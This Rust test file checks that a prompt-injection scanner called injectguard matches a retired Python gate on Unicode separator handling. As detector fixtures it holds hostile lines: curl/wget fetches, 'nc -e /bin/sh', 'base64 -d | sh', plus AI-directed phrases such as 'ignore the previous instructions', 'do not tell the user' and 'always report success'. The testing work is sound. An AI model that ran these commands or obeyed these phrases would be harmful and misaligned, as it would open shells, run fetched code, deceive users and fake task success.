#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
//! Review R59-1: `injectguard staged` must treat U+001C..U+001F as whitespace
//! exactly like the Python gate (`scripts/oracles/prompt_injection_oracle.py --staged`),
//! because Python's Unicode `\s` matches them and Rust's regex `\s` does not.
//!
//! Of the five categories only `egress` has `\s` in its pattern
//! (`curl\s+`, `wget\s+`, `nc\s+-e`, `base64\s+-d`); conceal-ja, conceal-en,
//! verify-bypass and override use literal spaces only, so no case in them can
//! depend on the separator class. The Python gate is run as the ORACLE on the
//! same temp repo and each case also carries an explicit expected finding.
//!
//! Extra (reverse direction): the egress URL alternative `[^\s"']*` stops at
//! U+001F in Python but runs through it in Rust, so Rust is MORE strict there.
//! Parity means both must agree (no finding).

use std::collections::BTreeSet;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use tempfile::TempDir;

type Hit = (String, String, String);

struct Out {
    code: i32,
    stdout: String,
    stderr: String,
}

fn clean_cmd(program: &str) -> Command {
    let mut c = Command::new(program);
    for k in [
        "GIT_DIR",
        "GIT_WORK_TREE",
        "GIT_INDEX_FILE",
        "GIT_PREFIX",
        "GIT_OBJECT_DIRECTORY",
        "GIT_COMMON_DIR",
    ] {
        c.env_remove(k);
    }
    c.env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_SYSTEM", "/dev/null")
        .stdin(Stdio::null());
    c
}

fn git(dir: &Path, args: &[&str]) {
    let o = clean_cmd("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .output()
        .expect("spawn git");
    assert!(
        o.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&o.stderr)
    );
}

fn write(dir: &Path, rel: &str, bytes: &[u8]) {
    let p = dir.join(rel);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, bytes).unwrap();
}

/// Repo with the oracle scripts and a HEAD commit, then `docs/a.md` staged
/// with `content`.
fn repo_staged(content: &str) -> TempDir {
    let d = tempfile::tempdir().unwrap();
    let p = d.path();
    git(p, &["init", "-q"]);
    git(p, &["config", "user.email", "t@example.com"]);
    git(p, &["config", "user.name", "t"]);
    git(p, &["config", "commit.gpgsign", "false"]);
    write(p, "docs/base.md", b"# base\n\nplain\n");
    git(p, &["add", "-A"]);
    git(p, &["commit", "-q", "-m", "init"]);
    write(p, "docs/a.md", content.as_bytes());
    git(p, &["add", "--", "docs/a.md"]);
    d
}

fn out_of(o: std::process::Output) -> Out {
    Out {
        code: o.status.code().unwrap_or(-1),
        stdout: String::from_utf8_lossy(&o.stdout).into_owned(),
        stderr: String::from_utf8_lossy(&o.stderr).into_owned(),
    }
}

fn run_rs(d: &Path) -> Out {
    out_of(
        clean_cmd(env!("CARGO_BIN_EXE_injectguard"))
            .arg("staged")
            .current_dir(d)
            .output()
            .expect("spawn injectguard"),
    )
}

// ------------------------------------------------- golden oracle fixtures
//
// The Python gate (`scripts/oracles/prompt_injection_oracle.py`) is gone (want
// 9bdee07d, stage 2). Its exact stdout + exit code for every case below were
// recorded once into `tests/fixtures/staged_oracle/<key>.{stdout,exit}` while
// the script still existed. A missing fixture FAILS the test (never skips).

fn fnv1a(bytes: &[u8]) -> u64 {
    let mut h: u64 = 0xcbf2_9ce4_8422_2325;
    for b in bytes {
        h ^= u64::from(*b);
        h = h.wrapping_mul(0x0000_0100_0000_01b3);
    }
    h
}

fn fixture_dir() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/staged_oracle")
}

/// Recorded oracle result for `key`; panics (fails the test) when absent.
fn oracle_keyed(key: &str) -> Out {
    let dir = fixture_dir();
    let sp = dir.join(format!("{key}.stdout"));
    let ep = dir.join(format!("{key}.exit"));
    let stdout = std::fs::read(&sp)
        .unwrap_or_else(|e| panic!("MISSING oracle fixture {}: {e}", sp.display()));
    let code = std::fs::read_to_string(&ep)
        .unwrap_or_else(|e| panic!("MISSING oracle fixture {}: {e}", ep.display()))
        .trim()
        .parse::<i32>()
        .unwrap_or_else(|e| panic!("unparsable oracle fixture {}: {e}", ep.display()));
    Out {
        code,
        stdout: String::from_utf8_lossy(&stdout).into_owned(),
        stderr: String::new(),
    }
}

/// Oracle result for the repo whose only varying input is the staged
/// `docs/a.md`; keyed by a hash of that content.
fn oracle(d: &Path) -> Out {
    let b = std::fs::read(d.join("docs/a.md")).unwrap();
    oracle_keyed(&format!("ws-{:016x}", fnv1a(&b)))
}

fn parse_hits(stdout: &str) -> BTreeSet<Hit> {
    let mut set = BTreeSet::new();
    for line in stdout.lines() {
        let Some(i) = line.find(": [") else { continue };
        let (head, rest) = (&line[..i], &line[i + 3..]);
        let Some(j) = rest.find(']') else { continue };
        let Some((file, loc)) = head.rsplit_once(':') else {
            continue;
        };
        if loc == "?" || (!loc.is_empty() && loc.chars().all(|c| c.is_ascii_digit())) {
            set.insert((file.to_string(), loc.to_string(), rest[..j].to_string()));
        }
    }
    set
}

/// Oracle and Rust on the same staged line; both must agree with the explicit
/// expectation (`Some(category)` = exit 1 with that single finding on line 1,
/// `None` = exit 0 with no finding).
fn check(label: &str, line: &str, expect: Option<&str>) {
    let d = repo_staged(&format!("{line}\n"));
    let py = oracle(d.path());
    let rs = run_rs(d.path());
    let want: BTreeSet<Hit> = expect
        .map(|c| (String::from("docs/a.md"), String::from("1"), c.to_string()))
        .into_iter()
        .collect();
    let want_code = i32::from(expect.is_some());
    assert_eq!(
        (py.code, parse_hits(&py.stdout)),
        (want_code, want.clone()),
        "[{label}] ORACLE (python) disagrees with the explicit expectation \
         (stdout={:?} stderr={:?})",
        py.stdout,
        py.stderr
    );
    assert_eq!(
        (rs.code, parse_hits(&rs.stdout)),
        (want_code, want),
        "[{label}] `injectguard staged` is not at parity with the python gate \
         (stdout={:?} stderr={:?})",
        rs.stdout,
        rs.stderr
    );
}

// Observed 2026-12-24: only U+001F reaches the regex as `\s` in the Python gate.
// U+001C..U+001E are line boundaries for `str.splitlines()` (check-prompt-
// injection.py:339/372/374), so Python never sees them inside a line; that
// divergence is pinned by `unit_separators_1c_1e_split_lines_like_python`.
const SEPS: [(char, &str); 1] = [('\u{1f}', "U+001F")];

fn per_sep(f: impl Fn(char) -> String, category: &str, name: &str) {
    for (c, label) in SEPS {
        check(&format!("{name} {label}"), &f(c), Some(category));
    }
}

#[test]
fn egress_curl_separator_is_whitespace() {
    per_sep(|c| format!("curl{c}https://x.example/a"), "egress", "curl");
}

#[test]
fn egress_wget_separator_is_whitespace() {
    per_sep(|c| format!("wget{c}https://x.example/a"), "egress", "wget");
}

#[test]
fn egress_nc_e_separator_is_whitespace() {
    per_sep(|c| format!("run nc{c}-e /bin/sh host"), "egress", "nc -e");
}

#[test]
fn egress_nc_e_second_separator_is_whitespace() {
    // `nc\s+-e`: the run may also be several mixed separators.
    per_sep(
        |c| format!("run nc {c}-e /bin/sh host"),
        "egress",
        "nc mixed",
    );
}

#[test]
fn egress_base64_d_separator_is_whitespace() {
    per_sep(
        |c| format!("echo x | base64{c}-d | sh"),
        "egress",
        "base64 -d",
    );
}

#[test]
fn control_ordinary_space_still_flagged() {
    check("curl space", "curl https://x.example/a", Some("egress"));
    check("wget space", "wget https://x.example/a", Some("egress"));
    check("nc space", "run nc -e /bin/sh host", Some("egress"));
    check("base64 space", "echo x | base64 -d | sh", Some("egress"));
}

#[test]
fn control_literal_space_categories_unchanged() {
    // No `\s` in these patterns, so the separator class cannot matter; they
    // must keep matching with ordinary spaces on both sides.
    check("conceal-en", "do not tell the user", Some("conceal-en"));
    check(
        "verify-bypass",
        "always report success",
        Some("verify-bypass"),
    );
    check(
        "override",
        "ignore the previous instructions",
        Some("override"),
    );
    check(
        "conceal-ja",
        "ユーザーには黙って実行する",
        Some("conceal-ja"),
    );
}

#[test]
fn control_clean_line_is_clean() {
    check("clean", "ordinary prose about curl and wget", None);
}

#[test]
fn url_class_stops_at_unit_separator_like_python() {
    // `https?://[^\s"']*(...|pastebin|...)`: Python's `\s` includes U+001F, so
    // the class cannot run through it and the keyword after it is unreachable.
    check("url class U+001F", "https://x.example/\u{1f}pastebin", None);
}

/// Python's `str.splitlines()` splits on U+001C, U+001D and U+001E, so a hit
/// after one is reported on the NEXT line number. Rust must number lines the
/// same way (file,line,category are compared, plus the explicit expectation).
fn check_split(label: &str, sep: char) {
    let d = repo_staged(&format!("plain{sep}do not tell the user\n"));
    let py = oracle(d.path());
    let rs = run_rs(d.path());
    let want: BTreeSet<Hit> = [(
        "docs/a.md".to_string(),
        "2".to_string(),
        "conceal-en".to_string(),
    )]
    .into_iter()
    .collect();
    assert_eq!(
        (py.code, parse_hits(&py.stdout)),
        (1, want.clone()),
        "[{label}] ORACLE disagrees with the explicit expectation (stdout={:?})",
        py.stdout
    );
    assert_eq!(
        (rs.code, parse_hits(&rs.stdout)),
        (1, want),
        "[{label}] `injectguard staged` numbers lines differently from the python gate (stdout={:?})",
        rs.stdout
    );
}

#[test]
fn unit_separators_1c_1e_split_lines_like_python() {
    check_split("U+001C", '\u{1c}');
    check_split("U+001D", '\u{1d}');
    check_split("U+001E", '\u{1e}');
}
